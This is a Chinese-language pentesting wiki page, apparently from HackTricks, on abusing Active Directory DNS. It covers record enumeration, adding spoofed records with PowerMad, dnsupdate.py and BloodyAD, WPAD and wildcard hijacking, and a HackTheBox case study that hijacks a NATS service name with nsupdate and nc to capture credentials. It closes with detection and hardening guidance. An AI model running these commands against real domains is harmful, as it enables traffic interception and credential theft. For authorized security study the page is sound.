# <span class="translation-source-anchor" id="ad-dns-records"></span>AD DNS 记录

{{#include ../../banners/hacktricks-training.md}}

默认情况下，Active Directory 中的**任何用户**都可以**枚举所有 DNS 记录**，包括域或林 DNS 区域中的记录，类似于区域传送（在 AD 环境中，用户可以列出 DNS 区域的子对象）。

工具 [**adidnsdump**](https://github.com/dirkjanm/adidnsdump) 可用于对区域中的**所有 DNS 记录**进行**枚举**和**导出**，以便侦察内部网络 用于内部网络侦察。<sup>[[4]](#references)</sup>

```bash
git clone https://github.com/dirkjanm/adidnsdump
cd adidnsdump
pip install .

# Enumerate the default zone and resolve the "hidden" records
adidnsdump -u domain_name\\username ldap://10.10.10.10 -r

# Quickly list every zone (DomainDnsZones, ForestDnsZones, legacy zones,…)
adidnsdump -u domain_name\\username ldap://10.10.10.10 --print-zones

# Dump a specific zone (e.g. ForestDnsZones)
adidnsdump -u domain_name\\username ldap://10.10.10.10 --zone _msdcs.domain.local -r

cat records.csv
```

>  adidnsdump v1.4.0（2025 年 4 月）新增 JSON/Greppable（`--json`）输出、多线程 DNS 解析，以及绑定到 LDAPS 时对 TLS 1.2/1.3 的支持  

了解更多信息，请阅读 [https://dirkjanm.io/getting-in-the-zone-dumping-active-directory-dns-with-adidnsdump/](https://dirkjanm.io/getting-in-the-zone-dumping-active-directory-dns-with-adidnsdump/)<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="creating--modifying-records-adidns-spoofing"></span>创建/修改记录（ADIDNS 欺骗）

由于 **Authenticated Users** 组默认对区域 DACL 拥有**Create Child**权限，任何域帐户（或计算机帐户）都可以注册其他记录。这可用于劫持流量、诱导 NTLM 中继，甚至完全控制域。

### <span class="translation-source-anchor" id="powermad--invoke-dnsupdate-powershell"></span>PowerMad / Invoke-DNSUpdate（PowerShell）

```powershell
Import-Module .\Powermad.ps1

# Add A record evil.domain.local → attacker IP
Invoke-DNSUpdate -DNSType A -DNSName evil -DNSData 10.10.14.37 -Verbose

# Delete it when done
Invoke-DNSUpdate -DNSType A -DNSName evil -DNSData 10.10.14.37 -Delete -Verbose
```

### <span class="translation-source-anchor" id="impacket--dnsupdatepy--python"></span>Impacket – dnsupdate.py（Python）

```bash
# add/replace an A record via secure dynamic-update
python3 dnsupdate.py -u 'DOMAIN/user:Passw0rd!' -dc-ip 10.10.10.10 -action add -record evil.domain.local -type A -data 10.10.14.37
```

*（dnsupdate.py 随 Impacket ≥0.12.0 一同提供）*

### BloodyAD

```bash
bloodyAD -u DOMAIN\\user -p 'Passw0rd!' --host 10.10.10.10 dns add A evil 10.10.14.37
```

---

## <span class="translation-source-anchor" id="common-attack-primitives"></span>常见攻击手法

1. **通配符记录** – `*.<zone>`可将 AD DNS 服务器变为企业范围内的响应器，类似于 LLMNR/NBNS 欺骗。攻击者可利用它捕获 NTLM 哈希，或将其转发到 LDAP/SMB。（需要禁用 WINS 查找。）<sup>[[1]](#references)</sup>    
2. **WPAD 劫持** – 添加 `wpad`（或添加指向攻击者主机的 **NS** 记录，以绕过 Global-Query-Block-List），并透明代理出站 HTTP 请求以窃取凭据。Microsoft 已修补通配符/DNAME 绕过漏洞（CVE-2018-8320），但**NS 记录仍然有效**。<sup>[[1]](#references)</sup>    
3. **接管陈旧条目** – 认领先前分配给某台工作站的 IP 地址后，关联的 DNS 条目仍会解析，因此无需触碰 DNS，即可实施基于资源的约束委派或 Shadow Credentials 攻击。    
4. **DHCP → DNS 欺骗** – 在默认的 Windows DHCP+DNS 部署中，同一子网内未经身份验证的攻击者可以发送伪造的 DHCP 请求，触发动态 DNS 更新，从而覆盖任何现有 A 记录（包括域控制器记录）（Akamai“DDSpoof”，2023）。这会造成 Kerberos/LDAP 中间人攻击，并可能导致完全接管域。<sup>[[2]](#references)</sup>    
5. **Certifried（CVE-2022-26923）** – 修改你控制的计算机帐户的 `dNSHostName`，注册匹配的 A 记录，然后为该名称申请证书，以冒充域控制器。**Certipy** 或 **BloodyAD** 等工具可以全自动完成这一流程。  

包含[序列化目标信息](../ntlm/README.md#ntlm--kerberos-reflection-via-serialized-spns-cve-2025-33073)的 AD DNS 记录可成为有条件中继链的一环：调用方需要拥有创建记录的权限， 还需要一条诱导路径，使目标计算机向该名称进行身份验证，以及一个能够接受由此产生的身份验证的中继目标。应单独评估目标协议；传入连接上的 SMB 签名本身并不能确定 HTTPS WinRM 目标是否接受中继。补丁级别、名称处理方式、扩展保护和服务配置都可能改变结果。

---

### <span class="translation-source-anchor" id="internal-service-hijacking-via-stale-dynamic-records-nats-case-study"></span>通过陈旧动态记录劫持内部服务（NATS 案例研究）

当动态更新对所有经过身份验证的用户开放时，**已注销的服务名称可能会被重新注册，并指向攻击者的基础设施**。Mirage HTB DC 在 DNS 清理后暴露了主机名 `nats-svc.mirage.htb`，因此任何低权限用户都可以：<sup>[[3]](#references)</sup>

1. **确认记录已不存在**，并使用 `dig` 获取 SOA：

```bash
dig @dc01.mirage.htb nats-svc.mirage.htb
```

2. **重新创建记录**，使其指向自己控制的外部/VPN 接口：

```bash
nsupdate
> server 10.10.11.78
> update add nats-svc.mirage.htb 300 A 10.10.14.2
> send
```

3. **冒充明文服务**。NATS 客户端会先等待一条 `INFO { ... }` 横幅，然后才发送凭据，因此只需复制真实代理的合法横幅即可窃取机密：

```bash
# Capture a single INFO line from the real service and replay it to victims
nc 10.10.11.78 4222 | head -1 | nc -lnvp 4222
```

任何解析到被劫持名称的客户端都会立即向监听器泄露其 JSON `CONNECT` 帧（包括 `"user"`/`"pass"`）。在攻击者主机上运行官方 `nats-server -V` 二进制文件、关闭其日志脱敏功能，或直接用 Wireshark 嗅探会话，都能获得相同的明文凭据，因为 TLS 是可选的。

4. **利用捕获的凭据横向移动**——在 Mirage 中，窃取的 NATS 账户拥有 JetStream 访问权限，从而暴露了历史认证事件，其中包含可重复使用的 AD 用户名/密码。

此模式适用于所有依赖不安全 TCP 握手的 AD 集成服务（HTTP API、RPC、MQTT 等）：一旦 DNS 记录遭到劫持，攻击者就成了该服务。
有关代理端枚举和保留消息的操作流程，请参阅 参见 [NATS / JetStream 渗透测试](../../network-services-pentesting/4222-pentesting-nats.md)。

---

## <span class="translation-source-anchor" id="detection--hardening"></span>检测与加固

* 拒绝 **已验证用户** 在敏感区域拥有 *创建所有子对象* 权限，并将动态更新委派给 DHCP 专用账户。
* 如果必须使用动态更新，请将区域设为 **仅安全更新**，并在 DHCP 中启用 **名称保护**，以确保只有所有者计算机对象才能覆盖自己的记录。
* 监控 DNS Server 事件 ID 257/252（动态更新）、770（区域传送），以及对 `CN=MicrosoftDNS,DC=DomainDnsZones` 的 LDAP 写入操作。
* 使用有意设置为无害的记录或全局查询阻止列表，屏蔽危险名称（`wpad`、`isatap`、`*`）。
* 保持 DNS 服务器及时修补——例如，RCE 漏洞 CVE-2024-26224 和 CVE-2024-26231 的 **CVSS 评分达到 9.8**，且可远程攻击域控制器。  



## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [ADIDNS 再探：WPAD、GQBL 及更多内容](https://www.netspi.com/blog/technical-blog/network-pentesting/adidns-revisited/)（2018 年，至今仍是通配符/WPAD 攻击的事实标准参考资料）
- [2] [滥用 DHCP DNS 动态更新伪造 DNS 记录](https://www.akamai.com/blog/security-research/spoofing-dns-by-abusing-dhcp)（2023 年 12 月）
- [3] [HackTheBox Mirage：串联 NFS 信息泄露、动态 DNS 滥用、NATS 凭据窃取、JetStream 机密与 Kerberoasting](https://0xdf.gitlab.io/2025/11/22/htb-mirage.html)
- [4] [进入区域：使用 adidnsdump 转储 Active Directory DNS](https://dirkjanm.io/getting-in-the-zone-dumping-active-directory-dns-with-adidnsdump/)
{{#include ../../banners/hacktricks-training.md}}
